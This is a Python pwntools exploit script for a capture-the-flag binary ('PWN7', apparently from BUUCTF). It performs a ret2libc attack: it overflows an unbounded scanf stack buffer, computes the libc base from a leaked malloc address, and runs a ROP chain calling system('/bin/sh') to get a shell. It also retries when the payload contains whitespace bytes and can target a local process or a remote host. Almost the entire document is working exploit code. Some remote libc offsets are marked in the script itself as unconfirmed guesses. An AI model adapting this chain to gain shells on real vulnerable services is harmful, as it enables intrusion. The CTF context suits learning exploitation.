#!/usr/bin/env python3
# PWN7 (BUUCTF) — ret2libc exploit
#
# Vulnerability: main() reads into a 256-byte stack buffer via scanf("%s")
# with NO length bound -> stack overflow. The binary also dlopen()s libc and
# leaks the address of malloc() ("your gift : %p"), giving us a libc base.
#
# Protections: x86-64, PIE off (base 0x400000), NX on, Partial RELRO, no canary, stripped.
#
# Chain:  b'A'*OFFSET + pop_rdi + binsh + ret + system
#   - OFFSET = 0x118  (buf @ rbp-0x110 -> saved rip @ rbp+8)
#   - pop_rdi = 0x400e23  (in-binary, PIE off)
#   - the extra `ret` fixes glibc `system` movaps stack alignment
#
# NOTE: scanf("%s") stops at whitespace bytes (0x09-0x0d, 0x20). Addresses are
# mostly ASLR-random in their low bytes, so a whitespace byte can truncate the
# payload -> the exploit detects it and retries with a fresh ASLR layout.

from pwn import *
import sys

context(arch='amd64', os='linux', log_level='info')

# ---- binary constants (PIE off) ----
POP_RDI = 0x400e23   # pop rdi ; ret
OFFSET  = 0x118      # buffer -> saved RIP

# ---- libc offsets ----
# Local Kali (glibc 2.43) — VERIFIED locally:
LIBC_LOCAL = {
    'malloc': 0xa4f70,
    'system': 0x543f0,
    'binsh':  0x1ab192,
    'ret':    0x28676,   # single `ret` gadget for stack alignment
}
# Remote (glibc 2.23, libc6_2.23-0ubuntu11.3_amd64) — offsets given in brief;
# malloc offset is NOT yet confirmed, verify against the real remote libc
# (libc.rip / libc-database) before use.
LIBC_REMOTE = {
    'malloc': 0x84020,   # TODO: confirm for the actual remote libc build
    'system': 0x453a0,
    'binsh':  0x18ce57,
    'ret':    0x470a0,   # TODO: any clean `ret` in 2.23 works; 0x470a0 is a guess
}

WHITESPACE = b' \t\n\x0b\x0c\r'


def build_payload(leak_malloc, offs):
    base   = leak_malloc - offs['malloc']
    system = base + offs['system']
    binsh  = base + offs['binsh']
    ret    = base + offs['ret']
    payload = b'A' * OFFSET + p64(POP_RDI) + p64(binsh) + p64(ret) + p64(system)
    return payload, (base, system, binsh)


def pwn(io, offs, max_tries=60):
    for attempt in range(1, max_tries + 1):
        io.recvuntil(b'your gift : ')
        leak = int(io.recvuntil(b'\n', drop=True), 16)
        payload, (base, system, binsh) = build_payload(leak, offs)
        bad = [hex(b) for b in payload if b in WHITESPACE]
        if bad:
            log.warning('attempt %d: whitespace byte in payload %s -> retry', attempt, bad)
            io.close()
            io = new_io()
            continue
        log.info('malloc=%#x base=%#x system=%#x binsh=%#x', leak, base, system, binsh)
        io.sendline(payload)          # trailing \n terminates scanf("%s")
        io.sendline(b'echo PWNED_OK')
        data = io.recvrepeat(1.5)
        if b'PWNED_OK' in data:
            log.success('got shell')
            io.interactive()
            return True
        log.warning('attempt %d: no shell (crash?) -> retry', attempt)
        io.close()
        io = new_io()
    log.error('failed after %d attempts', max_tries)
    return False


# ---- target selection ----
host = None   # set to remote host
port = None   # set to remote port

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        offs = LIBC_LOCAL
        new_io = lambda: process('./pwn')
    elif host and port:
        offs = LIBC_REMOTE
        new_io = lambda: remote(host, port, ssl=True, sni=host)
    else:
        print('usage: python3 exp.py local   (or set host/port and run with remote)')
        sys.exit(1)

    io = new_io()
    pwn(io, offs)
